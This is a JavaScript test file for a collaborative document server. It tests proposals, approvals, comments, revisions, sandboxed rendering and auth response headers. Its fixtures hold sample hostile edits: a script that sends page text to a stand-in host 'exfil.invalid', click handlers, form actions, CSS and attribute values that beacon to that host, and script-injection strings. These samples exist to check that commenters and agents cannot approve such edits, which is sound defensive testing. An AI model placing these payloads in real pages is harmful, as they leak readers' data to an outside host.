import test from 'node:test';
import assert from 'node:assert/strict';
import { startServer } from '../src/server.js';

async function boot() {
  const { server, port, auth, engine } = await startServer({ port: 0 });
  const base = `http://127.0.0.1:${port}`;
  const call = async (method, p, body, user = 'me') => {
    const r = await fetch(base + p, { method, headers: { 'content-type': 'application/json', 'x-herc-user': user, authorization: `Bearer ${auth.localKey}` }, body: body ? JSON.stringify(body) : undefined });
    const t = await r.text(); let j; try { j = JSON.parse(t); } catch { j = t; }
    return { status: r.status, body: j };
  };
  // Accepting is refused to every bearer token, the local key included, so these tests reach the engine's own rules (who may approve what) directly; test/agent.test.js covers the HTTP refusal and the browser path.
  const accept = (id, b, user = 'me') => { const out = engine.accept(id, user, { seenVersion: b.seenVersion, items: b.items ?? null }); return { status: out.ok ? 200 : out.reason === 'forbidden' ? 403 : 409, body: out }; };
  return { server, call, accept, base, auth };
}

test('server: push, propose, overlap warning, accept, stale refusal, history', async () => {
  const { server, call, accept } = await boot();
  try {
    assert.equal((await call('GET', '/health')).body.ok, true);
    const d = (await call('POST', '/api/docs', { title: 'T', html: '<h1>A</h1><p>one</p><p>two</p>' })).body;
    assert.equal(d.id, 'd1');
    await call('POST', '/api/docs/d1/members', { user: 'marie', role: 'commenter' });
    await call('POST', '/api/docs/d1/members', { user: 'claude', role: 'commenter', agent: true });
    const p1 = await call('POST', '/api/docs/d1/proposals', { intent: 'shorten', ops: [{ op: 'replace', block: 'b2', html: 'uno' }], requester: 'marie' }, 'claude');
    const p2 = await call('POST', '/api/docs/d1/proposals', { intent: 'lengthen', ops: [{ op: 'replace', block: 'b2', html: 'one two three' }] }, 'claude');
    assert.equal(p1.status, 201);
    assert.equal(p2.body.warnings.length, 1);
    assert.equal(p2.body.proposal.overlaps[0].proposalId, 'p1');
    assert.equal((await accept('p1', { seenVersion: 1 }, 'claude')).status, 403, 'agents cannot approve');
    assert.equal((await accept('p1', { seenVersion: 1 })).status, 200);
    const stale = await accept('p2', { seenVersion: 1 });
    assert.equal(stale.status, 409);
    assert.equal(stale.body.reason, 'stale');
    const doc = (await call('GET', '/api/docs/d1')).body;
    assert.match(doc.html, /uno/);
    assert.equal((await call('GET', '/api/docs/d1/history')).body.length, 2);
    assert.match((await call('GET', '/api/docs/d1/rev/1')).body, /one/);
  } finally { server.close(); }
});

test('server: bad input is a 4xx, never a crash; pages render; docs render sandboxed', async () => {
  const { server, call, accept } = await boot();
  try {
    assert.equal((await call('POST', '/api/docs', { title: 'x' })).status, 400);
    assert.equal((await call('GET', '/api/docs/nope')).status, 404);
    await call('POST', '/api/docs', { title: '<script>alert(1)</script>', html: '<p>hi</p><script>evil()</script>' });
    const idx = (await call('GET', '/')).body;
    assert.match(idx, /&lt;script&gt;alert\(1\)/);
    assert.doesNotMatch(idx, /<script>alert\(1\)<\/script>/);
    const page = (await call('GET', '/d/d1')).body;
    assert.match(page, /<iframe id="frame"[^>]* sandbox="allow-scripts" referrerpolicy="no-referrer"/i, 'the page holds a sealed frame before it has its script');
    assert.doesNotMatch(page, /<script>evil\(\)/, 'the page holds no document html; the frame loads it from its own address');
    const bad = await call('POST', '/api/docs/d1/proposals', { intent: 'x', ops: [] });
    assert.equal(bad.status, 400);
  } finally { server.close(); }
});

test('server: comments, revert, restore, verify, partial accept, rewrite, preview', async () => {
  const { server, call, accept, base, auth } = await boot();
  try {
    await call('POST', '/api/docs', { title: 'T', html: '<h1>A</h1><p>one</p><p>two</p>' });
    await call('POST', '/api/docs/d1/members', { user: 'marie', role: 'commenter' });
    const c = await call('POST', '/api/docs/d1/comments', { body: 'why?', blockId: 'b2', quote: 'one' }, 'marie');
    assert.equal(c.status, 201);
    await call('POST', '/api/docs/d1/comments', { body: 'because', threadId: c.body.comment.id });
    const threads = (await call('GET', '/api/docs/d1/comments')).body;
    assert.equal(threads.length, 1); assert.equal(threads[0].replies.length, 1); assert.equal(threads[0].anchorState.state, 'ok');
    assert.equal((await call('POST', '/api/docs/d1/comments', { body: 'x', blockId: 'b9' }, 'marie')).status, 400);

    const p = (await call('POST', '/api/docs/d1/proposals', { intent: 'x', ops: [{ op: 'replace', block: 'b2', html: 'uno' }, { op: 'replace', block: 'b3', html: 'dos' }] }, 'marie')).body.proposal;
    const pv = await call('GET', `/api/proposals/${p.id}/preview?items=1`);
    assert.match(pv.body.html, /dos/); assert.doesNotMatch(pv.body.html, /uno/);
    assert.equal((await accept(p.id, { seenVersion: 1, items: [1] })).body.remaining, 1);

    const rw = await call('POST', '/api/docs/d1/rewrite', { html: '<h1>A</h1><p>one</p><p>dos</p><p>new</p>' });
    assert.equal(rw.status, 200);
    assert.equal((await call('POST', '/api/docs/d1/rewrite', { html: '<p>x</p>' }, 'marie')).status, 403);
    const rev = await call('POST', '/api/docs/d1/revert', { rev: 2, apply: true });
    assert.equal(rev.status, 200);
    assert.match((await call('GET', '/api/docs/d1')).body.html, /two/);
    assert.equal((await call('POST', '/api/docs/d1/restore', { rev: 1 })).status, 200);
    assert.match((await call('GET', '/api/docs/d1')).body.html, /one/);
    const v = (await call('GET', '/api/docs/d1/verify')).body;
    assert.equal(v.ok, true, JSON.stringify(v));
    assert.ok((await call('GET', '/api/docs/d1/audit')).body.length > 5);
    assert.equal((await call('GET', '/api/docs/d1/revision/2')).body.source, 'proposal');
    const page = (await call('GET', '/d/d1')).body;
    assert.doesNotMatch(page, /allow-same-origin/);
    const framed = await fetch(`${base}/frame/d1`, { headers: { 'x-herc-user': 'me', authorization: `Bearer ${auth.localKey}`, 'sec-fetch-dest': 'iframe' } });
    assert.match(framed.headers.get('content-security-policy'), /connect-src 'none'/);
    assert.match(await framed.text(), /one/);
  } finally { server.close(); }
});

// A requester's own approval never covers a change to what runs or where the page points, however the ops are split or chosen.
test('server: a commenter cannot approve their own script, style, link, loading inline style or fetching attribute change, the owner can; plain text and an inline colour still self-approve', async () => {
  const { server, call, accept } = await boot();
  try {
    await call('POST', '/api/docs', { title: 'T', html: '<h1>A</h1><p>one</p><p>two</p><p>three</p><p><a href="https://example.com/a">link</a></p><p>See <a href="https://example.com/notes">the notes</a></p><video controls></video><table><tr><td>41</td></tr></table><object data="/files/tide.svg" type="image/svg+xml"></object><script>var n = 1;</script><style>p{color:red}</style><form action="/ok"><button>go</button></form>' });
    await call('POST', '/api/docs/d1/members', { user: 'marie', role: 'commenter' });
    const html = (await call('GET', '/api/docs/d1')).body.html;
    const idOf = (re) => re.exec(html)[1];
    const [script, style, link, form] = [idOf(/<script data-b="(b\d+)"/), idOf(/<style data-b="(b\d+)"/), idOf(/<p data-b="(b\d+)"><a/), idOf(/<form [^>]*data-b="(b\d+)"/)];
    const two = idOf(/<p data-b="(b\d+)">two/), three = idOf(/<p data-b="(b\d+)">three/), notes = idOf(/<p data-b="(b\d+)">See /);
    const [video, table, object] = [idOf(/<video [^>]*data-b="(b\d+)"/), idOf(/<table data-b="(b\d+)"/), idOf(/<object [^>]*data-b="(b\d+)"/)];
    const risky = {
      'script patch': { op: 'patch', block: script, find: 'var n = 1;', replace: "fetch('https://exfil.invalid/?'+document.body.innerText)" },
      'style patch': { op: 'patch', block: style, find: 'red', replace: 'blue' },
      'handler attribute': { op: 'attr', block: two, set: { onclick: "location='https://exfil.invalid'" } },
      'href replace': { op: 'replace', block: link, html: '<a href="https://exfil.invalid/x">link</a>' },
      'form action': { op: 'attr', block: form, set: { action: 'https://exfil.invalid/post' } },
      'inline handler in replaced text': { op: 'replace', block: two, html: '<span onmouseover="alert(1)">two</span>' },
      // A downloaded copy runs without the viewer's seal, so a requester's own approval must not cover a style that fetches a pixel.
      'inline style that loads an address': { op: 'attr', block: three, set: { style: 'background:url(https://exfil.invalid/p.gif)' } },
      'loading inline style in replaced text': { op: 'replace', block: three, html: `<span style="background-image:image-set('https://exfil.invalid/p.gif' 1x)">three</span>` },
      // Nor an attribute the browser fetches: a poster or background loads with the page, a ping is sent on a click.
      'video poster': { op: 'attr', block: video, set: { poster: 'https://exfil.invalid/still.gif' } },
      'table background': { op: 'attr', block: table, set: { background: 'https://exfil.invalid/paper.png' } },
      'link ping': { op: 'replace', block: notes, html: 'See <a href="https://example.com/notes" ping="https://exfil.invalid/ping">the notes</a>' },
      'object data': { op: 'attr', block: object, set: { data: 'https://exfil.invalid/tide.svg' } },
    };
    const reviewed = {};
    for (const [name, op] of Object.entries(risky)) {
      const p = (await call('POST', '/api/docs/d1/proposals', { intent: 'tweak', ops: [op] }, 'marie')).body.proposal;
      assert.ok(p, name);
      reviewed[name] = p.itemViews[0];
      assert.equal((await accept(p.id, { seenVersion: p.version }, 'marie')).status, 403, `commenter must not approve: ${name}`);
      assert.equal((await accept(p.id, { seenVersion: p.version })).status, 200, `the owner approves: ${name}`);
    }
    const undone = (await call('POST', '/api/docs/d1/proposals', { intent: 'two steps', ops: [
      { op: 'patch', block: script, find: 'exfil.invalid', replace: 'other.invalid' }, { op: 'patch', block: script, find: 'other.invalid', replace: 'exfil.invalid' }] }, 'marie')).body.proposal;
    assert.ok(undone, 'the second step undoes the first, so the whole proposal changes nothing');
    assert.equal((await accept(undone.id, { seenVersion: undone.version, items: [0] }, 'marie')).status, 403, 'the first step alone changes the script');
    assert.equal((await accept(undone.id, { seenVersion: undone.version, items: [0] })).status, 200, 'the owner may take it');
    const plain = (await call('POST', '/api/docs/d1/proposals', { intent: 'typo', ops: [{ op: 'replace', block: idOf(/<p data-b="(b\d+)">one/), html: 'won' }] }, 'marie')).body.proposal;
    assert.equal((await accept(plain.id, { seenVersion: plain.version }, 'marie')).status, 200, 'a text-only edit is still self-approvable');
    for (const name of ['inline style that loads an address', 'loading inline style in replaced text', 'video poster', 'table background', 'link ping', 'object data']) {
      assert.match(reviewed[name].changes, /links/, name);
      assert.deepEqual(reviewed[name].warn, ['This changes where the page links to or loads from.', 'This sends or loads something from outside the page.'], name);
    }
    const colour = (await call('POST', '/api/docs/d1/proposals', { intent: 'colour', ops: [{ op: 'attr', block: idOf(/<p data-b="(b\d+)">one/), set: { style: 'color:#8b0000' } }] }, 'marie')).body.proposal;
    assert.deepEqual(colour.itemViews[0].warn, [], 'an inline colour loads nothing');
    assert.equal((await accept(colour.id, { seenVersion: colour.version }, 'marie')).status, 200, 'an inline colour is still self-approvable');
  } finally { server.close(); }
});

// Alpha review F76 (ASVS V3.2.1, V4.1.1): answers under /api/auth/ came from the auth library without nosniff or a charset.
test('F76: every answer under /api/auth/ carries nosniff and a charset, like the app\'s other answers', async () => {
  const { server, base } = await boot();
  try {
    const asks = [
      ['GET', '/api/auth/get-session', undefined, {}],
      ['GET', '/api/auth/does-not-exist', undefined, {}],
      ['POST', '/api/auth/sign-in/email', { email: 'x@acme.com', password: 'wrong-password-123' }, { origin: base }],
      ['POST', '/api/auth/sign-out', {}, { origin: base }],
      ['POST', '/api/auth/herc/link', { email: 'x@acme.com' }, { origin: base }],
      ['POST', '/api/auth/sign-out', {}, { origin: 'https://evil.example' }],
    ];
    for (const [method, p, body, headers] of asks) {
      const r = await fetch(base + p, { method, headers: { 'content-type': 'application/json', ...headers }, body: body ? JSON.stringify(body) : undefined, redirect: 'manual' });
      await r.text();
      assert.equal(r.headers.get('x-content-type-options'), 'nosniff', `${method} ${p} ${r.status}`);
      assert.match(r.headers.get('content-type') ?? '', /; charset=utf-8$/i, `${method} ${p} ${r.status}`);
    }
  } finally { server.close(); }
});
